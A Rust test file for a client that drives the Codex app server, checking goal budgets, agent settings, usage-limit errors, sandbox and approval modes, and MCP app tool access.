    let (clear, _) = goal_request(&mut driver, Ask::Restore, &goal);
    assert_eq!(clear["method"], "thread/goal/clear");
    let reading = read(
        &mut driver,
        json!({"id": clear["id"], "result": {"cleared": true}}),
    );
    let set = written(&reading.writes);
    assert_eq!(
        set[0]["params"],
        json!({"threadId": THREAD, "objective": "ship", "status": "active",
               "tokenBudget": 100, "origin": "user"})
    );
    // With none left, it is not put back: Codex takes no budget of none,
    // and one of none would be no budget at all.
    let spent = Goal {
        tokens_used: 1000,
        status: GoalStatus::BudgetSpent,
        ..goal
    };
    let control = Control::Goal {
        ask: Ask::Restore,
        goal: Box::new(spent),
    };
    assert_eq!(
        driver.control(&control).unwrap_err(),
        "the goal's budget is spent, so it is not put back"
    );
}

#[test]
fn a_budget_is_changed_on_the_goal_codex_has_less_what_chord_carried() {
    let mut driver = ready();
    // Chord carried 600 tokens from before Codex was given it back, and
    // Codex spent 400 more, so Codex counts 400 of its own.
    let goal = Goal {
        tokens_used: 1000,
        carried_tokens: 600,
        ..Goal::new("ship", Some(2000), GoalEngine::Native, 0).unwrap()
    };
    let (line, key) = goal_request(&mut driver, Ask::Budget, &goal);
    assert_eq!(line["method"], "thread/goal/set");
    assert_eq!(
        line["params"],
        json!({"threadId": THREAD, "status": "active", "tokenBudget": 1400, "origin": "user"})
    );
    let reading = read(
        &mut driver,
        json!({"id": line["id"], "result": {"goal": codex_goal("active")}}),
    );
    let answer = serde_json::to_value(heard_goal(&codex_goal("active"))).unwrap();
    assert_eq!(goal_answers(reading.replies), [(key, Ok(answer))]);

    // No limit is sent as none.
    let unlimited = Goal {
        budget: None,
        ..goal
    };
    let (line, _) = goal_request(&mut driver, Ask::Budget, &unlimited);
    assert_eq!(line["params"]["tokenBudget"], Value::Null);
    assert!(line["params"].get("objective").is_none());
}

#[test]
fn a_budget_tells_codex_the_goal_is_active_only_where_it_goes_on_or_was_spent() {
    let mut driver = ready();
    let goal = Goal::new("ship", Some(2000), GoalEngine::Native, 0).unwrap();
    // A goal whose budget was spent, as an undo puts it back, is told it is
    // active, and Codex stops it again where the budget has no room.
    let spent = Goal {
        status: GoalStatus::BudgetSpent,
        ..goal.clone()
    };
    let (line, _) = goal_request(&mut driver, Ask::Budget, &spent);
    assert_eq!(line["params"]["status"], "active");
    // A paused, met, stuck or waiting goal is told no status, so Codex
    // keeps the one it has.
    let paused = Goal {
        paused: true,
        ..goal.clone()
    };
    let standing = [
        GoalStatus::Met,
        GoalStatus::Stuck,
        GoalStatus::WaitsForLimit,
        GoalStatus::Stopped,
    ];
    let others = standing.into_iter().map(|status| Goal {
        status,
        ..goal.clone()
    });
    for goal in std::iter::once(paused).chain(others) {
        let (line, _) = goal_request(&mut driver, Ask::Budget, &goal);
        assert_eq!(line["method"], "thread/goal/set");
        assert!(line["params"].get("status").is_none(), "{goal:?}");
        assert_eq!(line["params"]["tokenBudget"], 2000);
    }
}

#[test]
fn a_goal_set_the_core_gave_up_on_is_not_sent_after_its_clear() {
    let mut driver = ready();
    let goal = Goal::new("ship", None, GoalEngine::Native, 0).unwrap();
    let (clear, key) = goal_request(&mut driver, Ask::Set, &goal);
    driver.forget(&key);
    let reading = read(
        &mut driver,
        json!({"id": clear["id"], "result": {"cleared": true}}),
    );
    assert!(reading.writes.is_empty());
    assert!(reading.replies.is_empty());
    // Nor is its answer taken, where the set went before the core gave up.
    let (clear, key) = goal_request(&mut driver, Ask::Set, &goal);
    let reading = read(
        &mut driver,
        json!({"id": clear["id"], "result": {"cleared": true}}),
    );
    let set = written(&reading.writes);
    driver.forget(&key);
    let reading = read(
        &mut driver,
        json!({"id": set[0]["id"], "result": {"goal": codex_goal("active")}}),
    );
    assert!(reading.replies.is_empty());
}

/// The models with Fast on the first alone.
fn models_with_tiers() -> Value {
    let mut listed = models();
    listed["data"][0]["serviceTiers"] =
        json!([{"id": "priority", "name": "Fast", "description": "2x speed, increased usage"}]);
    listed["data"][1]["serviceTiers"] = json!([]);
    listed
}

fn own_settings(events: &[Event]) -> Vec<crate::integrated::AgentSetting> {
    events
        .iter()
        .rev()
        .find_map(|event| match event {
            Event::AgentSettings { settings } => Some(settings.clone()),
            _ => None,
        })
        .expect("the settings were told")
}

fn message_params(driver: &mut AppServer) -> Value {
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    line["params"].clone()
}

#[test]
fn codex_s_own_settings_start_the_thread_and_go_with_each_turn() {
    let chosen: crate::integrated::AgentValues = [
        ("speed", "priority"),
        ("summary", "detailed"),
        ("search", "live"),
    ]
    .into_iter()
    .map(|(key, value)| (key.to_string(), value.to_string()))
    .collect();
    let vars = HashMap::new();
    let mut driver = launch_with(&vars, |launch| launch.agent = &chosen);
    let opening = written(&driver.opening());
    let reading = read(
        &mut driver,
        json!({"id": opening[0]["id"], "result": {"userAgent": "chord/0.177.4 (Mac OS)"}}),
    );
    let writes = written(&reading.writes);
    let id = |method: &str| writes.iter().find(|l| l["method"] == method).unwrap()["id"].clone();
    let thread = writes
        .iter()
        .find(|l| l["method"] == "thread/start")
        .unwrap();
    assert_eq!(thread["params"]["config"]["web_search"], "live");
    assert!(thread["params"].get("serviceTier").is_none());
    let mut told = Vec::new();
    for answer in [
        json!({"id": id("thread/start"), "result": thread_started()}),
        json!({"id": id("model/list"), "result": models_with_tiers()}),
        json!({"id": id("account/read"), "result": {"account": {"type": "chatgpt"}}}),
        json!({"id": id("config/read"), "result": config()}),
    ] {
        told.extend(read(&mut driver, answer).events);
    }
    let ready = told
        .iter()
        .position(|e| matches!(e, Event::Ready { .. }))
        .unwrap();
    assert!(matches!(told[ready + 1], Event::AgentSettings { .. }));
    let listed = own_settings(&told);
    assert_eq!(
        crate::integrated::chosen_values(&listed),
        chosen,
        "each shows as set"
    );

    let params = message_params(&mut driver);
    assert_eq!(params["serviceTier"], "priority");
    assert_eq!(params["summary"], "detailed");
}

#[test]
fn a_model_without_the_tier_runs_at_the_standard_one_and_says_so() {
    let mut driver = fresh();
    handshake(&mut driver, json!({"account": {"type": "chatgpt"}}));
    driver.own.read_models(&models_with_tiers());
    let Ok(Sending::Local { events, .. }) = driver.control(&Control::SetAgentSetting {
        key: "speed".into(),
        value: "priority".into(),
    }) else {
        panic!("set here");
    };
    let speed = own_settings(&events)
        .into_iter()
        .find(|s| s.key == "speed")
        .unwrap();
    assert_eq!((speed.value.as_str(), speed.held), ("priority", None));

    let Ok(Sending::Local { events, .. }) = driver.control(&Control::SetModel("gpt-b".into()))
    else {
        panic!("set here");
    };
    let speed = own_settings(&events)
        .into_iter()
        .find(|s| s.key == "speed")
        .unwrap();
    assert_eq!(speed.held.as_deref(), Some("GPT B has no Fast"));
    assert_eq!(message_params(&mut driver)["serviceTier"], "default");
}

#[test]
fn a_setting_codex_does_not_take_is_refused_and_nothing_unchosen_is_sent() {
    let mut driver = ready();
    for (key, value) in [("speed", "warp"), ("summary", "loud"), ("colour", "red")] {
        let control = Control::SetAgentSetting {
            key: key.into(),
            value: value.into(),
        };
        assert!(driver.control(&control).is_err(), "{key} {value}");
    }
    let params = message_params(&mut driver);
    assert!(params.get("serviceTier").is_none());
    assert!(params.get("summary").is_none());
}

#[test]
fn a_web_search_changed_mid_session_waits_for_the_next_start() {
    let mut driver = ready();
    let Ok(Sending::Local { events, .. }) = driver.control(&Control::SetAgentSetting {
        key: "search".into(),
        value: "disabled".into(),
    }) else {
        panic!("set here");
    };
    let search = own_settings(&events)
        .into_iter()
        .find(|s| s.key == "search")
        .unwrap();
    assert_eq!(search.value, "disabled");
    assert!(search.later.is_some());
    let params = message_params(&mut driver);
    assert!(params.get("config").is_none() && params.get("webSearch").is_none());
}

#[test]
fn only_a_structured_exhausted_usage_error_emits_limit_reached() {
    for (info, retry, expected) in [
        ("usageLimitExceeded", false, true),
        ("usageLimitExceeded", true, false),
        ("httpConnectionFailed", false, false),
        ("unauthorized", false, false),
        ("modelRefusal", false, false),
    ] {
        let mut driver = ready();
        turn(&mut driver, "Check it.");
        let out = read(
            &mut driver,
            notification(
                "error",
                json!({"threadId":THREAD,"turnId":"turn-1","willRetry":retry,"error":{"message":"You've hit your usage limit.","codexErrorInfo":info}}),
            ),
        );
        assert_eq!(
            out.events
                .iter()
                .any(|e| matches!(e, Event::LimitReached { .. })),
            expected,
            "{info}"
        );
    }
    let mut driver = ready();
    let out = read(
        &mut driver,
        notification(
            "error",
            json!({"willRetry":false,"error":{"codexErrorInfo":"usageLimitExceeded"}}),
        ),
    );
    assert!(!out
        .events
        .iter()
        .any(|e| matches!(e, Event::LimitReached { .. })));
}

#[test]
fn exhausted_aggregate_readings_do_not_refuse_a_turn() {
    let (mut driver, id) = ready_reading();
    let out = read(&mut driver, rate_limits_read(&id, rate_limits(100, 100)));
    assert!(!out
        .events
        .iter()
        .any(|e| matches!(e, Event::LimitReached { .. })));
}

#[test]
fn a_structured_usage_refusal_in_the_completed_turn_is_reported_once() {
    let mut driver = ready();
    turn(&mut driver, "Review it.");
    let mut end = completed("failed");
    end["params"]["turn"]["error"] =
        json!({"message":"No usage left.","codexErrorInfo":"usageLimitExceeded"});
    let out = read(&mut driver, end);
    assert_eq!(
        out.events
            .iter()
            .filter(|e| matches!(e, Event::LimitReached { .. }))
            .count(),
        1
    );
}

#[test]
fn full_access_reading_only_asks_the_user_and_keeps_the_selected_mode() {
    let (mut driver, start, out) =
        ready_in("full-access", "user", |launch| launch.reads_only = true);
    assert_eq!(start["approvalPolicy"], "on-request");
    assert_eq!(start["sandbox"], "read-only");
    assert_eq!(start["approvalsReviewer"], "user");
    assert_eq!(ready_mode(&out).as_deref(), Some("full-access"));
    let first = sent_turn(&mut driver, M1);
    assert_eq!(first["sandboxPolicy"]["type"], "readOnly");
    assert_eq!(first["approvalPolicy"], "on-request");
    assert_eq!(first["approvalsReviewer"], "user");
    read(
        &mut driver,
        notification(
            "thread/settings/updated",
            json!({
                "threadId": THREAD, "threadSettings": {
                    "approvalPolicy": "on-request", "sandboxPolicy": first["sandboxPolicy"], "approvalsReviewer": "user",
                }
            }),
        ),
    );
    assert_eq!(driver.mode.as_deref(), Some("full-access"));
    driver.control(&Control::SetReadsOnly(false)).unwrap();
    let editing = sent_turn(&mut driver, M2);
    assert_eq!(editing["approvalPolicy"], "never");
    assert_eq!(editing["sandboxPolicy"]["type"], "dangerFullAccess");
    driver.control(&Control::SetReadsOnly(true)).unwrap();
    let reads = sent_turn(&mut driver, M1);
    assert_eq!(reads["approvalPolicy"], "on-request");
    assert_eq!(reads["sandboxPolicy"]["type"], "readOnly");
    assert_eq!(reads["approvalsReviewer"], "user");
}

#[test]
fn a_refusal_explanation_codex_cannot_take_is_visible_without_a_phantom_message() {
    let mut driver = ready();
    driver.control(&Control::SetReadsOnly(true)).unwrap();
    turn(&mut driver, M1);
    let refused = read(
        &mut driver,
        server_request(
            81,
            "item/fileChange/requestApproval",
            json!({
                "threadId": THREAD, "turnId": "turn-1", "itemId": "f1",
            }),
        ),
    );
    let writes = written(&refused.writes);
    let explanation = &writes[1];
    let failed = read(
        &mut driver,
        json!({
            "id": explanation["id"], "error": {"code": -32600, "message": "turn ended"},
        }),
    );
    assert!(matches!(&failed.events[..], [Event::Notice { message, .. }]
        if message.contains("did not take Chord's permission explanation: turn ended")));
    assert!(failed.unsteered.is_empty());
    assert!(failed.writes.is_empty());
}

#[test]
fn full_access_picked_while_a_turn_is_on_its_way_keeps_the_reading_role() {
    for reads_only in [false, true] {
        let (mut driver, _, _) = ready_in(
            "auto-review",
            if reads_only { "user" } else { "auto_review" },
            |launch| launch.reads_only = reads_only,
        );
        let first: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
        driver
            .control(&Control::SetMode("full-access".into()))
            .unwrap();
        read(
            &mut driver,
            notification(
                "thread/settings/updated",
                json!({
                    "threadId": THREAD, "threadSettings": {"approvalPolicy":"on-request", "sandboxPolicy":{"type":"workspaceWrite"}, "approvalsReviewer":"user"},
                }),
            ),
        );
        assert_eq!(driver.mode.as_deref(), Some("full-access"));
        events(
            &mut driver,
            &[named(&first, "turn-1"), completed("completed")],
        );
        let next = sent_turn(&mut driver, M2);
        assert_eq!(
            next["approvalPolicy"],
            if reads_only { "on-request" } else { "never" }
        );
        assert_eq!(
            next["sandboxPolicy"]["type"],
            if reads_only {
                "readOnly"
            } else {
                "dangerFullAccess"
            }
        );
        assert_eq!(next["approvalsReviewer"], "user");
    }
}

#[test]
fn mcp_app_uses_the_call_registration_and_only_app_visible_tools() {
    let mut driver = ready();
    driver.version = Some("0.178.0".into());
    turn(&mut driver, "ask");
    let completed = item(
        "item/completed",
        json!({
            "type":"mcpToolCall","id":"origin","status":"completed","server":"local",
            "tool":"show","environmentId":"env","arguments":{"x":1},"result":{"content":[]}
        }),
    );
    let discovery = written(&read(&mut driver, completed).writes);
    assert_eq!(discovery[0]["method"], "mcpServerStatus/list");
    assert_eq!(
        discovery[0]["params"],
        json!({"serverName":"local","threadId":THREAD,"environmentId":"env"})
    );
    let answer = read(
        &mut driver,
        json!({"id":discovery[0]["id"],"result":{"data":[
            {"name":"local","environmentId":"other","tools":{}},
            {"name":"local","environmentId":"env","tools":{
                "show":{"name":"show","_meta":{"ui":{"resourceUri":"ui://demo/app"}}},
                "hidden":{"name":"hidden","_meta":{"ui":{"visibility":["model"]}}},
                "next":{"name":"next","_meta":{"ui":{"visibility":["app"]}}}
            }}
        ]}}),
    );
    let Event::McpApp { token, .. } = &answer.events[0] else {
        panic!()
    };
    let request = |action| Control::McpApp {
        token: token.clone(),
        action,
    };
    for name in ["hidden", "unknown"] {
        assert!(driver
            .control(&request(json!({"name":name,"arguments":{}})))
            .is_err());
    }
    let Sending::Request { line, .. } = driver.control(&request(json!("read"))).unwrap() else {
        panic!()
    };
    let read_call: Value = serde_json::from_str(&line).unwrap();
    assert_eq!(
        read_call["params"],
        json!({"threadId":THREAD,"environmentId":"env","server":"local","originCallId":"origin","uri":"ui://demo/app"})
    );
    let bad = read(
        &mut driver,
        json!({"id":read_call["id"],"result":{"contents":[{"uri":"ui://wrong/app","mimeType":"text/html;profile=mcp-app","text":"html"}]}}),
    );
    assert!(bad.replies[0].1.is_err());
    let Sending::Request { line, .. } = driver
        .control(&request(
            json!({"name":"next","arguments":{},"server":"other","_meta":{"x":1}}),
        ))
        .unwrap()
    else {
        panic!()
    };
    let sent: Value = serde_json::from_str(&line).unwrap();
    assert_eq!(
        sent["params"],
        json!({"threadId":THREAD,"environmentId":"env","server":"local","tool":"next","arguments":{}})
    );
    let (home, _folder) = crate::run::tests::started(
        "mcp-app-policy",
        crate::team::QUICK_FIX,
        &[("rev", "Reviewer", true)],
    );
    for (reads_only, mode, run, reason) in [
        (true, "auto", false, "reads only"),
        (false, "read-only", false, "Plan"),
        (false, "auto", true, "team run"),
    ] {
        driver.reads_only = reads_only;
        driver.mode = Some(mode.into());
        driver.run = run.then(|| (home.to_path_buf(), "lead".into()));
        let resource = json!({"contents":[{"uri":"ui://demo/app","mimeType":crate::mcp_apps::MIME,"text":"html"}]});
        assert_eq!(
            driver.resource(token, resource).unwrap()["tools"],
            json!([])
        );
        let refused = driver
            .control(&request(json!({"name":"next","arguments":{}})))
            .unwrap_err();
        assert!(refused.contains(reason), "{refused}");
    }
    driver.reads_only = false;
    driver.mode = Some("auto".into());
    driver.run = None;
    assert!(driver
        .control(&request(json!({"name":"next","arguments":{}})))
        .is_ok());
    driver.thread = Some("other".into());
    assert!(driver.control(&request(json!("read"))).is_err());
}

#[test]
fn codex_present_app_is_local_even_without_discovery() {
    for attached in [true, false] {
        let mut driver = ready();
        driver.tool_server = attached.then(|| "daemon".into());
        turn(&mut driver, "show");
        let input = json!({"resource":{"uri":"ui://demo/view","mimeType":"text/html;profile=mcp-app","text":"<button>Open</button>"}});
        let result = crate::mcp_apps::present(&input).unwrap();
        let out = read(
            &mut driver,
            item(
                "item/completed",
                json!({"type":"mcpToolCall","id":"c","server":"chord","tool":"present_app","arguments":input,"status":"completed","result":result}),
            ),
        );
        assert!(out.writes.is_empty());
        let Some(Event::McpApp {
            token, auto_open, ..
        }) = out.events.last()
        else {
            panic!("{out:?}")
        };
        let Sending::Local { reply, .. } = driver
            .control(&Control::McpApp {
                token: token.clone(),
                action: json!("read"),
            })
            .unwrap()
        else {
            panic!()
        };
        assert_eq!(reply["html"], "<button>Open</button>");
        assert_eq!(*auto_open, attached);
    }
}

#[test]
fn exhausted_codex_windows_reset_when_the_last_one_opens() {
    for (session, week, reset, kind) in [
        (100, 100, 1_900_500_000, LimitKind::Weekly),
        (100, 20, 1_900_000_000, LimitKind::Session),
    ] {
        let (mut driver, id) = ready_reading();
        read(
            &mut driver,
            rate_limits_read(&id, rate_limits(session, week)),
        );
        turn(&mut driver, "Review it.");
        let out = read(
            &mut driver,
            notification(
                "error",
                json!({"threadId":THREAD,"turnId":"turn-1","willRetry":false,"error":{"message":"No usage left","codexErrorInfo":"usageLimitExceeded"}}),
            ),
        );
        assert_eq!(
            out.events
                .iter()
                .filter_map(|e| if let Event::LimitReached { window, resets_at } = e {
                    Some((*window, *resets_at))
                } else {
                    None
                })
                .collect::<Vec<_>>(),
            vec![(Some(kind), Some(reset))]
        );
    }
}
